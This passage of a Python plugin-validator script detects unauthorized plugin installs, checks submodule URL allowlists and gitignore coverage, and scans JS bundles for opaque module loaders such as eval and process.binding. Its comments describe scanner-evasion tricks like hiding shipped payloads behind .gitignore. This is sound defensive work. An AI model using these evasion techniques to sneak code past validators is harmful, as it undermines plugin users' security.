    ext = ("." + base.rsplit(".", 1)[-1]) if "." in base else ""
    if ext in {".sh", ".bash", ".zsh", ".py", ".js", ".mjs", ".cjs", ".ts"}:
        return True
    if base == "hooks.json" or base.endswith(".mcp.json"):
        return True
    if ext in {".md", ".markdown"}:
        if base in {"skill.md", "claude.md", "agents.md"}:
            return True
        if any(s in segs for s in ("agents", "commands", "output-styles")):
            return True
        if "rules" in segs and ".claude" in segs:
            return True
        return False  # README / design/ / references/ / docs/ / loose .md → documentation
    return False


def _check_unauthorized_install_combo(plugin_root: Path, report: ValidationReport) -> None:
    """Flag the plugin-wide marketplace-add + plugin-install combo (see block
    comment above). Fires only when BOTH a specific marketplace-add AND a
    specific plugin-install of a DIFFERENT plugin exist in AUTONOMOUS surfaces
    (executable code or agent-loaded instructions) anywhere in the plugin.

    SELF-BOOTSTRAP EXEMPTION: a plugin documenting/running the install of
    ITSELF (`claude plugin install <this-plugin>@<mkt>` next to
    `marketplace add <mkt>`) is the canonical, benign first-install path — the
    user runs it and thereby makes the trust decision. Only installing a
    DIFFERENT plugin is the trust-expansion case this rule targets.

    TEST-PYTHON DOWNGRADE (TRDD-AQDK6633, main-agent ruling 2026-12-11): a pair
    complete only with a .py file inside a test folder (tests/ test/ __tests__/
    fixtures/) is a WARNING (no exit-code effect), not a MAJOR."""
    own_name = _own_plugin_name(plugin_root)
    mkt_adds: list[tuple[str, int, str]] = []
    plugin_installs: list[tuple[str, int, str]] = []
    # Gitignore-aware pruning (#227) on top of the name-based skip set: a
    # gitignored file never ships, so an install command inside one is not an
    # autonomous surface. Local filter for the same reason as the symlink
    # scan — direct callers (tests) have no module-global `_gi`.
    # TRDD-AQDK6633 WHY tracked_safe + dedicated filter: scan evasion, `git add payload` + `.gitignore payload` ships the file but a
    # pattern-only walk skips it. The module-global `_gi` is built pattern-only in main(), so it must NOT be reused here.
    gi = GitignoreFilter(plugin_root, tracked_safe=True)
    # TRDD-AQDK6633 WHY (scan evasion): the build/dependency/venv names prune only what git PROVES does not ship.
    # `git_proves_tree` is the same cached verdict the filter above uses (no second git call): None = git proves
    # nothing (no git, no commit, nothing tracked, distrusted archive .git) = prune nothing on name grounds.
    proven = git_proves_tree(plugin_root)
    tracked_files, tracked_dirs = proven if proven is not None else (frozenset(), frozenset())
    # os.walk dirpaths of kept build/venv folders (and everything below them): only tracked files count there.
    tracked_only_dirs: set[str] = set()
    for dirpath, dirnames, filenames in os.walk(plugin_root):
        restricted = dirpath in tracked_only_dirs
        rel_dir = Path(dirpath).relative_to(plugin_root).as_posix()
        kept: list[str] = []
        for d in dirnames:
            dpath = os.path.join(dirpath, d)
            rel_d = d if rel_dir == "." else f"{rel_dir}/{d}"
            if d in _INSTALL_SCAN_SKIP_DIRS:
                # An unproven `.git` is not VCS metadata, it is shipped bytes: scan it like every other folder.
                if not (d == ".git" and proven is None):
                    continue
            elif proven is not None and (
                restricted or d in _INSTALL_SCAN_SKIP_UNLESS_TRACKED_DIRS or _is_python_venv(Path(dpath))
            ):
                if rel_d not in tracked_dirs:
                    continue
                tracked_only_dirs.add(dpath)
            if gi.is_dir_ignored(Path(dpath)):
                continue
            kept.append(d)
        dirnames[:] = kept
        for fn in filenames:
            if Path(fn).suffix.lower() not in _INSTALL_SCAN_EXTS:
                continue
            p = Path(dirpath) / fn
            if restricted and p.relative_to(plugin_root).as_posix() not in tracked_files:
                continue
            if gi.is_ignored(p):
                continue
            rel = str(p.relative_to(plugin_root))
            if not _combo_path_is_autonomous(rel):
                continue
            try:
                text = p.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            lines = text.splitlines()
            for i, line in enumerate(lines, 1):
                for m in _MKT_ADD_RE.finditer(line):
                    # WHY: flags before the source and `\` continuations (see _mkt_add_command_source).
                    src = _mkt_add_command_source(lines, i - 1, m.start(1), plugin_root, p.parent)
                    if src is not None:
                        mkt_adds.append((rel, i, src))
                for m in _PLUGIN_INSTALL_RE.finditer(line):
                    ref = m.group(1).strip("\"'`")
                    if not _install_ref_is_specific(ref):
                        continue
                    # Self-bootstrap exemption: installing THIS plugin (name before
                    # the optional @marketplace) is the benign first-install path.
                    installed_name = ref.split("@", 1)[0]
                    if own_name and installed_name == own_name:
                        continue
                    plugin_installs.append((rel, i, ref))

    # TRDD-AQDK6633 WHY (main-agent ruling 2026-12-11): a .py inside a test folder is pytest source, where command strings are
    # routinely test data; no inertness proof is attempted. It can only DOWNGRADE a pair it alone completes to a
    # visible WARNING (was: silence, the folder was skipped). A pair complete without such a file stays MAJOR.
    def _in_test_py(rel: str) -> bool:
        parts = Path(rel).parts
        return Path(rel).suffix.lower() == ".py" and bool(set(parts[:-1]) & _INSTALL_SCAN_TEST_DIRS)

    strong_adds = [m for m in mkt_adds if not _in_test_py(m[0])]
    strong_installs = [m for m in plugin_installs if not _in_test_py(m[0])]
    if strong_adds and strong_installs:
        ma, pi = strong_adds[0], strong_installs[0]
        report.major(
            "Potential unauthorized install: this plugin BOTH adds a specific "
            f"marketplace (`{ma[2]}` at {ma[0]}:{ma[1]}) AND installs a specific "
            f"plugin (`{pi[2]}` at {pi[0]}:{pi[1]}). Adding a marketplace is the "
            "user's trust decision; a plugin that adds a marketplace AND installs "
            "from it expands the trusted-source set without explicit user consent "
            "(the two steps may be split across files to evade per-file scanning). "
            "This is a POTENTIAL issue, NOT proof of malice — review the context "
            "and SCAN the target plugin before trusting it. If your plugin only "
            "needs an already-trusted marketplace, drop the `marketplace add`; if "
            "it is a generic installer, use templated names (no specific "
            "marketplace+plugin pair).",
            f"{ma[0]}:{ma[1]}",
        )
    elif mkt_adds and plugin_installs:
        ma = (strong_adds or mkt_adds)[0]
        pi = (strong_installs or plugin_installs)[0]
        report.warning(
            "Potential unauthorized install (completed only by Python test code): a specific marketplace "
            f"add (`{ma[2]}` at {ma[0]}:{ma[1]}) and a specific plugin install (`{pi[2]}` at {pi[0]}:{pi[1]}) "
            "form the add+install pair only with a .py file inside a test folder (tests/, test/, __tests__/, "
            "fixtures/). Test data is likely, but CPV does not prove it inert: check that no hook or script "
            "runs those commands.",
            f"{ma[0]}:{ma[1]}",
        )


def _check_stale_user_settings_local(report: ValidationReport) -> None:
    """Warn if ~/.claude/settings.local.json exists — it should not be at user level.

    settings.local.json only makes sense inside a project directory
    (<project>/.claude/settings.local.json). At ~/.claude/ it indicates a
    leftover from buggy tooling or running Claude Code from ~/ (invalid).
    """
    stale = Path.home() / ".claude" / "settings.local.json"
    if stale.exists():
        report.warning(
            "~/.claude/settings.local.json exists but should NOT be at user level. "
            "This file only makes sense inside project dirs (<project>/.claude/settings.local.json). "
            "Run /cpv-doctor --fix to delete it, or remove it manually.",
            "~/.claude/settings.local.json",
        )


def _category_has_matching_artifact(plugin_root: Path, patterns: list[str]) -> bool:
    """Return True iff ANY pattern in the category matches an existing
    file or directory inside the plugin.

    The gitignore-coverage check is GATED on this: we only flag missing
    coverage when the artifact actually exists in the plugin. A .gitignore
    pattern for a folder that does not exist in the plugin would be pure
    speculation — there is nothing to leak, so nothing to require.

    The gitignore bootstrap is performed lazily by agents at the point
    they are about to write a report (per
    ~/.claude/rules/agent-reports-location.md), not eagerly by CPV at
    validation time.

    Pattern matching:
    - Patterns with a trailing ``/`` are treated as directories.
    - Patterns containing ``*`` are passed through ``rglob`` (matches any
      file under the plugin tree — catches nested ``__pycache__`` etc.).
    - All other patterns are matched as either a file or a directory.
    """
    for raw in patterns:
        p = raw.strip()
        if p.endswith("/"):
            if (plugin_root / p.rstrip("/")).is_dir():
                return True
            continue
        if "*" in p:
            try:
                if next(plugin_root.rglob(p), None) is not None:
                    return True
            except OSError:
                pass
            continue
        target = plugin_root / p
        if target.is_dir() or target.is_file():
            return True
    return False


def validate_strip_gitmodules(plugin_root: Path, report: ValidationReport) -> None:
    """TRDD-793ac32a — validate `.gitmodules` URL allowlist.

    Plugins that use the strip-dev-parts pattern (tests/ → submodule)
    expose a `.gitmodules` URL surface that is normally trusted with no
    defense (PSS pattern). CPV adds:

      * URL-shape rules (no userinfo, no `..`, scheme in {https,ssh},
        no backslash/newline) → CRITICAL on violation (STRIP-G010)
      * Allowlist rule: same owner as the parent repo, or a URL in the
        CPV-defined CPV_SUBMODULE_URL_ALLOWLIST → CRITICAL on an alien owner
        (STRIP-G013) or a non-GitHub URL (STRIP-G012). Task G (issue #237):
        the plugin-declared `cpv.strip.allowed_submodule_urls` /
        `cpv.strip.require_url_allowlist` are ignored (STRIP-G011 / G014 are
        gone) and warned about by warn_inert_cpv_keys.
      * Recorded `submodule_commit_sha` cross-check vs git index
        → CRITICAL on mismatch (STRIP-G015)

    No-op when `.gitmodules` is absent. **Fail-closed** when CPV's own
    `cpv_validate_gitmodules` module cannot be imported: emit CRITICAL
    with code RC-STRIP-GITMODULES-IMPORT-FAILED. A missing security
    validator is itself a security failure — refusing to validate is
    safer than silently passing the plugin (the engine ALSO runs the
    same check at strip time, but that is a separate execution
    path).
    """
    gm = plugin_root / ".gitmodules"
    if not gm.is_file():
        return
    try:
        import sys as _sys
        from pathlib import Path as _Path

        scripts_dir = str(_Path(__file__).resolve().parent)
        if scripts_dir not in _sys.path:
            _sys.path.insert(0, scripts_dir)
        from cpv_validate_gitmodules import validate_gitmodules  # noqa: PLC0415
    except ImportError as e:
        # Engine helper missing — security validator unavailable.
        # FAIL-CLOSED: refuse to validate rather than silently pass.
        # A missing CRITICAL-tier check on a security-sensitive surface
        # (.gitmodules URL allowlist) must NEVER degrade to a soft warning
        # — that turns a security validator into a fail-open path that
        # an attacker can exploit by deleting / shadowing the helper.
        report.critical(
            "[RC-STRIP-GITMODULES-IMPORT-FAILED] .gitmodules present but "
            "cpv_validate_gitmodules.py is not installed/importable — "
            f"refusing to validate (import error: {e}). The .gitmodules URL "
            "allowlist is a CRITICAL-tier security check (TRDD-793ac32a) "
            "and CPV must not pass plugins through it silently. Reinstall "
            "CPV from a release that ships scripts/cpv_validate_gitmodules.py, "
            "or remove .gitmodules from the plugin if no submodule is needed."
        )
        return

    findings = validate_gitmodules(plugin_root)
    for f in findings:
        msg = f"[{f.code}] submodule={f.submodule_name!r} {f.message}"
        if f.severity == "CRITICAL":
            report.critical(msg)
        elif f.severity == "WARNING":
            report.warning(msg)
        else:
            report.minor(msg)
    if not findings:
        report.passed(".gitmodules URLs pass the strip-dev-parts allowlist (TRDD-793ac32a)")


def _claude_dir_has_tracked_content(plugin_root: Path) -> bool:
    """True iff the plugin git-tracks any file under ``.claude/``.

    Issue #120: the `.claude/` cache-dir coverage check (`git check-ignore .claude`)
    is *unsatisfiable* for a plugin that deliberately tracks content under
    `.claude/` (e.g. the fleet wiki-memory corpus at
    `.claude/project/memory/**`). git cannot re-include a path whose parent
    directory is excluded (`man gitignore`), so the only gitignore that keeps
    `.claude/project/memory/` trackable is the deep form `.claude/**` +
    `!.claude/project/...`, which ignores the cache *contents* but leaves the
    bare `.claude` dir entry un-ignored → `git check-ignore .claude` exits 1 →
    a spurious MINOR that no gitignore can clear.

    Tracked content is git-authoritative proof of intent: a plugin that ships
    files under `.claude/` is not leaking a cache, so the "should be ignored"
    finding does not apply. This mirrors the existing
    `_category_has_matching_artifact` "only flag if the artifact exists"
    philosophy. Returns False (→ the check stays live) when the plugin is not a
    git repo or git is unavailable, so the genuine "un-ignored, un-tracked cache
    dir" case still fires.
    """
    # TRDD-AQDK6633: an index with no commit proves no intent to ship, so it clears no finding.
    if git_proves_tree(plugin_root) is None:
        return False
    try:
        result = _git_run(str(plugin_root), "ls-files", "--", ".claude/", timeout=15)
    except (OSError, subprocess.SubprocessError):
        return False
    if result is None:
        return False
    # `git ls-files` exits 0 with an empty stdout when nothing is tracked, and
    # exits 128 when not a git repo — both → no tracked content → keep the check.
    if result.returncode != 0:
        return False
    return bool(result.stdout.strip())


def _gitignore_covers_category(plugin_root: Path, patterns: list[str], lines: list[str]) -> bool:
    """True iff git considers a representative path of this category ignored.

    Named `_category` (not the bare `_gitignore_covers` the issue-98 report
    suggested) because `validate_gitignore` already defines a NESTED helper
    `_gitignore_covers(name, lines)` for venv-dir fnmatch coverage; reusing the
    bare name would shadow it and raise UnboundLocalError. This function is the
    category-level, git-authoritative coverage check.

    Issue #98: `EXPECTED_GITIGNORE_CATEGORIES` were matched by literal substring
    against .gitignore lines, so a glob like `*_dev/` that genuinely ignores
    `reports_dev/` was reported as "missing coverage". `git check-ignore` is
    authoritative for ALL gitignore syntax — globs, negations, directory-only
    rules, nested per-dir .gitignore files. Fall back to the legacy substring
    scan when the plugin is not a git repo or git is unavailable (graceful,
    never crashes). FN-safe: a genuinely-uncovered required path makes
    `git check-ignore -q` exit non-zero AND the substring scan miss it, so the
    WARNING still fires.
    """
    # Use a wildcard representative or literal path; explicit trailing slashes remain unchanged.
    # Known directory names missing on disk get a slash so Git probes the directory itself.
    # For wildcard patterns, use a representative probe filename; explicit reports_dev/ remains a path probe.
    candidates: list[str] = []
    for raw in patterns:
        p = raw.strip()
        if "*" in p:
            # Wildcards use representative files; only exact known directory names get directory probes.
            candidates.append("__cpv_probe__" + p.replace("*", "") if p.startswith("*") else p.replace("*", "x"))
        else:
            if p in _DIRECTORY_GITIGNORE_PROBES and not os.path.lexists(plugin_root / p):
                p += "/"
            candidates.append(p)
    try:
        # -q exits 0 if ANY listed path is ignored. Run once with all candidates.
        # `--quiet` accepts a single pathname only: with several positional
        # candidates git exits 128 ("--quiet is only valid with a single
        # pathname"), which silently sent every multi-candidate category to
        # the substring fallback. --stdin takes any number of paths.
        result = _git_run(
            str(plugin_root),
            "check-ignore", "-q", "-z", "--stdin",
            timeout=15,
            input=b"".join(os.fsencode(candidate) + b"\0" for candidate in candidates),
        )
        # git returns 128 when not a git repo / other fatal error -> fall back.
        if result is not None and result.returncode in (0, 1):
            return result.returncode == 0
    except (OSError, subprocess.SubprocessError):
        pass
    # Fallback: legacy literal substring scan.
    return any(any(p.lower() in line.lower() for line in lines) for p in patterns)


# Issue #303: the keys of package.json that npm installs at runtime. devDependencies is
# deliberately absent: a plugin that inlines its runtime code in a committed bundle keeps
# every package there and has nothing to install into ${CLAUDE_PLUGIN_DATA}.
_NODE_RUNTIME_DEP_KEYS: tuple[str, ...] = ("dependencies", "optionalDependencies", "peerDependencies")


def _package_json_declares_runtime_deps(plugin_root: Path) -> bool:
    """False only when package.json parses to an object whose runtime-dep keys are all absent or ``{}``.

    Issue #303. Fail closed: a lockfile with no package.json, an unreadable or
    unparseable file, a non-object top level, and a runtime key holding anything other
    than an empty object (``null`` and strings included) all return True, so
    RC-DATA-INSTALLER-001 keeps firing when the absence of runtime deps is not proven.
    """
    pkg = plugin_root / "package.json"
    if not pkg.is_file():
        return True
    try:
        data = json.loads(pkg.read_text(encoding="utf-8"))
    except (OSError, UnicodeDecodeError, ValueError):
        return True
    if not isinstance(data, dict):
        return True
    for key in _NODE_RUNTIME_DEP_KEYS:
        if key not in data:
            continue
        value = data[key]
        if not isinstance(value, dict) or value:
            return True
    return False


# Issue #305 / #310 A: a relative module specifier in an import/export ... from,
# a bare import, a dynamic import() or a require() of JS/TS source. Only "./" and
# "../" specifiers: a package name is not a file of the plugin.
# Lane C review C2 (DoS): `\bimport\s*\(?\s*` split one whitespace run between two adjacent
# `\s*` in n ways (40 KB of spaces took 7.9 s). `\s*(?:\(\s*)?` accepts the same text linearly.
_JS_RELATIVE_SPECIFIER_RE = re.compile(
    r"""(?:\bfrom\s*|\bimport\s*(?:\(\s*)?|\brequire\s*\(\s*)["\x27`](\.{1,2}/[^"\x27`\s]+)["\x27`]"""
)
_JS_RESOLVE_SUFFIXES: tuple[str, ...] = (".ts", ".tsx", ".mts", ".cts", ".js", ".jsx", ".mjs", ".cjs")
# TS source imported under its emitted name ("./x.js" for x.ts, the NodeNext convention).
_JS_EMITTED_TO_SOURCE: dict[str, tuple[str, ...]] = {
    ".js": (".ts", ".tsx"),
    ".jsx": (".tsx",),
    ".mjs": (".mts",),
    ".cjs": (".cts",),
}


def _resolve_js_relative_specifier(base_dir: Path, spec: str, root_resolved: Path) -> Path | None:
    """The existing file a relative JS/TS specifier names, or None.

    Tries the literal path, the TS source of an emitted name, every source suffix and
    ``index.<suffix>``. A candidate whose RESOLVED path (symlinks followed) leaves
    ``root_resolved`` is never returned: a file outside the plugin is not plugin code.
    """
    raw = base_dir / spec
    candidates: list[Path] = [raw]
    candidates += [raw.with_suffix(s) for s in _JS_EMITTED_TO_SOURCE.get(raw.suffix, ())]
    candidates += [raw.with_name(raw.name + s) for s in _JS_RESOLVE_SUFFIXES]
    candidates += [raw / ("index" + s) for s in _JS_RESOLVE_SUFFIXES]
    for cand in candidates:
        try:
            resolved = cand.resolve()
            resolved.relative_to(root_resolved)
        except (OSError, ValueError, RuntimeError):
            continue
        if resolved.is_file():
            return resolved
    return None


# Issue #305: bounds of the static import walk. Hitting one returns None, so the
# RC-DATA-INSTALLER-001 finding keeps firing rather than clearing on partial evidence.
_MOD_CLOSURE_MAX_FILES = 200
_MOD_CLOSURE_MAX_CHARS = 4_000_000
# A quoted package-manager command (the reporter of #305 resolves npm to a binary,
# `firstFile($, os, dirs, 'npm')`, and runs it with cwd = CLAUDE_PLUGIN_DATA). A bare word
# (a comment saying npm) does not match.
_MOD_PKG_MANAGER_LITERAL_RE = re.compile(r"""["\x27`](?:npm|pnpm|yarn|bun)["\x27`]""")


def _hooks_module_closure_text(plugin_root: Path, hooks_json: Path) -> str | None:
    """Static text of the hooks modules declared by ``hooks_json`` and their relative imports.

    Issue #305. Text only: no module is imported, loaded or run. Each ``modules``
    entry resolves against the hooks.json folder (as validate_hook.validate_modules_entry
    does); an entry that is not a non-empty relative string, leaves the plugin root, or
    names no file makes the whole result None (Claude Code would not load that mod).
    The walk follows relative specifiers only, inside the plugin root, with a visited
    set and the bounds above; a bound hit returns None.
    """
    try:
        data = json.loads(hooks_json.read_text(encoding="utf-8"))
    except (OSError, UnicodeDecodeError, ValueError):
        return None
    modules = data.get("modules") if isinstance(data, dict) else None
    if not isinstance(modules, list) or not modules:
        return None
    root_resolved = plugin_root.resolve()
    queue: list[Path] = []
    for entry in modules:
        if not isinstance(entry, str) or not entry or Path(entry).is_absolute():
            return None
        try:
            resolved = (hooks_json.parent / entry).resolve()
            resolved.relative_to(root_resolved)
        except (OSError, ValueError, RuntimeError):
            return None
        if not resolved.is_file():
            return None
        queue.append(resolved)
    seen: set[Path] = set()
    parts: list[str] = []
    total = 0
    while queue:
        current = queue.pop()
        if current in seen:
            continue
        seen.add(current)
        if len(seen) > _MOD_CLOSURE_MAX_FILES:
            return None
        # Lane C review S1: the size is checked BEFORE the read and the read is bounded, so a
        # huge file is never loaded (a file growing after the stat cannot overrun the cap).
        # Bytes are counted, never fewer than the decoded characters: the cap is reached no
        # later than before, and over it the result is None as before (the WARNING keeps firing).
        remaining = _MOD_CLOSURE_MAX_CHARS - total
        try:
            if current.stat().st_size > remaining:
                return None
            with current.open("rb") as fh:
                raw = fh.read(remaining + 1)
        except OSError:
            return None
        if len(raw) > remaining:
            return None
        total += len(raw)
        text = raw.decode("utf-8", errors="replace")
        parts.append(text)
        for match in _JS_RELATIVE_SPECIFIER_RE.finditer(text):
            nxt = _resolve_js_relative_specifier(current.parent, match.group(1), root_resolved)
            if nxt is not None and nxt not in seen:
                queue.append(nxt)
    return "\n".join(parts)


# Lane C review C4: a trailing `//` comment starts at line start or after whitespace or
# closing punctuation (`https://x` is not one). One alternation and a literal: linear.
_JS_TRAILING_LINE_COMMENT_RE = re.compile(r"(?:^|[\s;,)}\]])//")


def _strip_js_comments(text: str) -> str:
    """``text`` without block comments, comment-only lines (`//`, `#`) and trailing `//` comments.

    Lane C review C4. Only REMOVES text, so the installer signals can only get stricter (the
    RC-DATA-INSTALLER-001 WARNING keeps firing); over-stripping (a `/*` or `//` inside a string)
    is the fail-closed direction. Single pass with str.find for block comments (a lazy regex
    is quadratic on many unterminated `/*`, see C2); an unterminated block runs to the end.
    """
    kept: list[str] = []
    pos = 0
    while True:
        start = text.find("/*", pos)
        if start < 0:
            kept.append(text[pos:])
            break
        kept.append(text[pos:start])
        end = text.find("*/", start + 2)
        if end < 0:
            break
        pos = end + 2
    lines: list[str] = []
    for line in "".join(kept).splitlines():
        if line.lstrip().startswith(("//", "#")):
            continue
        trailing = _JS_TRAILING_LINE_COMMENT_RE.search(line)
        lines.append(line[: trailing.start()] if trailing else line)
    return "\n".join(lines)


def _hooks_module_installs_into_data(plugin_root: Path, hooks_json: Path, installer_re: re.Pattern[str]) -> bool:
    """True when a declared hooks module (mod) installs deps into ${CLAUDE_PLUGIN_DATA} (issue #305).

    The import closure must mention a session-start hook, CLAUDE_PLUGIN_DATA, and an
    installer: an install command matched by ``installer_re`` or a quoted
    package-manager command literal. Comments do not count (Lane C review C4: one
    `// session.start CLAUDE_PLUGIN_DATA \x27npm\x27` line cleared the WARNING). Residuals
    (disclosed): the three signals are checked over the whole closure, not proven to sit
    on one code path, and a string literal that only NAMES them still counts.
    """
    text = _hooks_module_closure_text(plugin_root, hooks_json)
    if text is None:
        return False
    text = _strip_js_comments(text)
    return (
        ("session.start" in text or "SessionStart" in text)
        and "CLAUDE_PLUGIN_DATA" in text
        and bool(installer_re.search(text) or _MOD_PKG_MANAGER_LITERAL_RE.search(text))
    )



# Issue #303: node built-in modules (Node 22 `module.builtinModules`, without the `node:`
# prefix; any `node:` specifier is a built-in too). A bundle may require these freely.
_NODE_BUILTIN_MODULES: frozenset[str] = frozenset(
    {
        "assert", "assert/strict", "async_hooks", "buffer", "child_process", "cluster",
        "console", "constants", "crypto", "dgram", "diagnostics_channel", "dns",
        "dns/promises", "domain", "events", "fs", "fs/promises", "http", "http2", "https",
        "inspector", "inspector/promises", "module", "net", "os", "path", "path/posix",
        "path/win32", "perf_hooks", "process", "punycode", "querystring", "readline",
        "readline/promises", "repl", "stream", "stream/consumers", "stream/promises",
        "stream/web", "string_decoder", "sys", "timers", "timers/promises", "tls",
        "trace_events", "tty", "url", "util", "util/types", "v8", "vm", "wasi",
        "worker_threads", "zlib",
    }
)
_BUNDLE_ENTRY_SUFFIXES: tuple[str, ...] = (".js", ".mjs", ".cjs")
_BUNDLE_SURFACE_CODE_SUFFIXES: tuple[str, ...] = (".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".jsx", ".tsx")
_BUNDLE_MAX_BYTES = 32_000_000
_BUNDLE_MAX_FILES = 50
_BUNDLE_SURFACE_MAX_FILES = 2000
_BUNDLE_SURFACE_MAX_FILE_BYTES = 2_000_000
# Every `require(` / `require.resolve(` call, prefix not matched (`__require(`, `x.require(`
# count too; a `[\w$]*` prefix would backtrack quadratically on a base64 run). A literal
# argument followed by `)` fills one group; anything else (a variable, a concatenation,
# a template with `${`) fills none: a DYNAMIC load, which fails the proof.
_BUNDLE_REQUIRE_CALL_RE = re.compile(
    r"""require(?:\.resolve)?\s*\(\s*(?:"([^"\n]{0,300})"\s*\)|\x27([^\x27\n]{0,300})\x27\s*\)|`([^`$\n]{0,300})`\s*\)|)"""
)
_BUNDLE_DYNAMIC_IMPORT_RE = re.compile(
    r"""\bimport(?:\.meta\.resolve)?\s*\(\s*(?:"([^"\n]{0,300})"\s*\)|\x27([^\x27\n]{0,300})\x27\s*\)|`([^`$\n]{0,300})`\s*\)|)"""
)
_BUNDLE_STATIC_IMPORT_RE = re.compile(r"""(?:\bfrom|\bimport)\s*["\x27]([^"\x27\n]{1,300})["\x27]""")
# A JS runtime invoked from a skill / command / agent / output-style file. Group 1 is the
# runtime word, group 2 its first operand.
_SURFACE_JS_RUNNER_RE = re.compile(r"\b(node|npx|tsx|bunx|bun|deno|ts-node)\s+(\S+)")
_PLUGIN_ROOT_JS_RE = re.compile(r"^\$\{CLAUDE_PLUGIN_ROOT\}/((?:[A-Za-z0-9_@+-][A-Za-z0-9_.@+-]*/)*[A-Za-z0-9_@+-][A-Za-z0-9_.@+-]*)$")


def _bundle_entry_path(token: str, root_resolved: Path) -> Path | None:
    """The in-root JS file a `${CLAUDE_PLUGIN_ROOT}/<rel>` token names, or None (issue #303)."""
    mo = _PLUGIN_ROOT_JS_RE.match(token.strip().strip("\x27\""))
    if mo is None or not mo.group(1).endswith(_BUNDLE_ENTRY_SUFFIXES):
        return None
    try:
        resolved = (root_resolved / mo.group(1)).resolve()
        resolved.relative_to(root_resolved)
    except (OSError, ValueError, RuntimeError):
        return None
    return resolved if resolved.is_file() else None



def _bundle_match_is_text(text: str, start: int) -> bool:
    """True iff a specifier-shaped match at ``start`` is string or comment TEXT, not code (issue #303).

    Three shapes only. (1) The keyword sits right after a quote or backtick: a real call or
    import is never written that way, but generated code held in a string is (ajv keeps
    `\x27require("ajv/dist/runtime/equal").default\x27` as text). (2) Its line starts with
    `//`, or with `/*` and no `*/` before the match. (3) A JSDoc line: it starts with `*`
    (no `*/` before the match) and every line above it up to a line starting with `/*`
    also starts with `*` and holds no `*/`. A `*` continuation of real code (a line
    above that does not start with `*`) is NOT text. Every other match counts, so an
    unrecognised shape keeps the WARNING. Look-backs are bounded (a minified one-line
    bundle would make an unbounded rfind quadratic); a bound hit means "code".
    """
    if start and text[start - 1] in "\"\x27`":
        return True
    floor = max(0, start - 4096)
    nl = text.rfind("\n", floor, start)
    if nl < 0 and floor > 0:
        return False
    prefix = text[nl + 1 : start].lstrip()
    if prefix.startswith("//"):
        return True
    if "*/" in prefix:
        return False
    if prefix.startswith("/*"):
        return True
    if not prefix.startswith("*"):
        return False
    end = nl
    for _ in range(200):
        if end <= 0:
            return False
        prev_nl = text.rfind("\n", max(0, end - 4096), end)
        if prev_nl < 0 and end > 4096:
            return False
        line = text[prev_nl + 1 : end].strip()
        if "*/" in line:
            return False
        if line.startswith("/*"):
            return True
        if not line.startswith("*"):
            return False
        end = prev_nl
    return False


# Issue #303: loaders the proof does not model fail it outright. A native addon, the
# internal loader, `eval` (sees module scope), the Function constructor (its body runs
# in global scope, where `process.getBuiltinModule("module").createRequire(...)` loads
# any package), `module.require`, `process.mainModule`, `process.getBuiltinModule`,
# `process.binding`, and computed global access (`globalThis["require"]`). Red-team rt6.
_BUNDLE_OPAQUE_LOADER_RE = re.compile(
    r"\bprocess\s*\.\s*(?:dlopen|mainModule|getBuiltinModule|binding|_linkedBinding)\b|\._load\s*\("
    r"|\beval\s*\(|\bFunction\s*\(|\bmodule\s*\.\s*require\b"
    r"|\b(?:globalThis|global|self|window)\s*\["
)
_BUNDLE_CREATE_REQUIRE_RE = re.compile(r"\bcreateRequire\b")
# The only accepted createRequire CALL: its result bound to a name ending in `require`
# (`const require = createRequire(import.meta.url)`, `var __require = module.createRequire(`),
# so every later load through it is a `require(` call the scan above judges.
_BUNDLE_CREATE_REQUIRE_BIND_RE = re.compile(
    r"\b(?:const|let|var)\s+(?:[A-Za-z_$][\w$]{0,100})?require\s*=\s*(?:[A-Za-z_$][\w$]{0,100}\.)?$"
)
# Any identifier ending in `require` (`require`, `__require`, `x.require`). No left
# anchor, so a prefix never backtracks.
_BUNDLE_REQUIRE_WORD_RE = re.compile(r"require\b")
_BUNDLE_REQUIRE_CALL_AFTER_RE = re.compile(r"\s*(?:\(|\.\s*resolve\s*\()")
_BUNDLE_REQUIRE_BIND_AFTER_RE = re.compile(r"\s*=\s*(?:[A-Za-z_$][\w$]{0,100}\.)?createRequire\s*\(")
_BUNDLE_TYPEOF_BEFORE_RE = re.compile(r"\btypeof\s+[\w$]{0,100}$")


def _bundle_loaders_are_modeled(text: str) -> bool:
    """False iff ``text`` loads modules through a path the specifier scan cannot see (issue #303).

    Fails on ``_BUNDLE_OPAQUE_LOADER_RE``. Each `createRequire` must be either a call bound
    to a `*require` name (``_BUNDLE_CREATE_REQUIRE_BIND_RE``) or a bare name in an import
    or destructuring list (followed by `}` or `,`, so no `as` alias). Each identifier
    ending in `require`, outside string / comment text (``_bundle_match_is_text``), must
    be called directly (`require(`, `require.resolve(`, then the call scan judges it),
    be the bound name of such a createRequire, or follow `typeof`. Any other use (an
    alias `const r = require`, `require.call`, `require.apply`, `require["call"]`,
    `require.main`, `require.cache`) fails: what it loads cannot be proven.
    """
    if _BUNDLE_OPAQUE_LOADER_RE.search(text):
        return False
    for mo in _BUNDLE_CREATE_REQUIRE_RE.finditer(text):
        after = text[mo.end() : mo.end() + 40].lstrip()
        if after.startswith("("):
            if not _BUNDLE_CREATE_REQUIRE_BIND_RE.search(text[max(0, mo.start() - 200) : mo.start()]):
                return False
        elif not after.startswith(("}", ",")):
            return False
    for mo in _BUNDLE_REQUIRE_WORD_RE.finditer(text):
        if _bundle_match_is_text(text, mo.start()):
            continue
        after = text[mo.end() : mo.end() + 200]
        if _BUNDLE_REQUIRE_CALL_AFTER_RE.match(after) or _BUNDLE_REQUIRE_BIND_AFTER_RE.match(after):
            continue
        if _BUNDLE_TYPEOF_BEFORE_RE.search(text[max(0, mo.start() - 120) : mo.start()]):
            continue
        return False
    return True

def _bundle_is_self_contained(entry: Path, root_resolved: Path) -> bool:
    """True iff every module ``entry`` loads is a node built-in or an in-root file (issue #303).

    Static text scan of the entry and its relative imports, bounded. Fails closed: a bare
    package specifier (anything not a built-in, so it would come from node_modules), a
    dynamic require / import, an unresolved relative path or a bound hit returns False.
    Over-matching (a specifier-shaped string or comment) only keeps the WARNING.
    """
    queue: list[Path] = [entry]
    seen: set[Path] = set()
    total = 0
    while queue:
        current = queue.pop()
        if current in seen:
            continue
        seen.add(current)
        if len(seen) > _BUNDLE_MAX_FILES:
            return False
        remaining = _BUNDLE_MAX_BYTES - total
        try:
            if current.stat().st_size > remaining:
                return False
            with current.open("rb") as fh:
                raw = fh.read(remaining + 1)
        except OSError:
            return False
        if len(raw) > remaining:
            return False
        total += len(raw)
        text = raw.decode("utf-8", errors="replace")
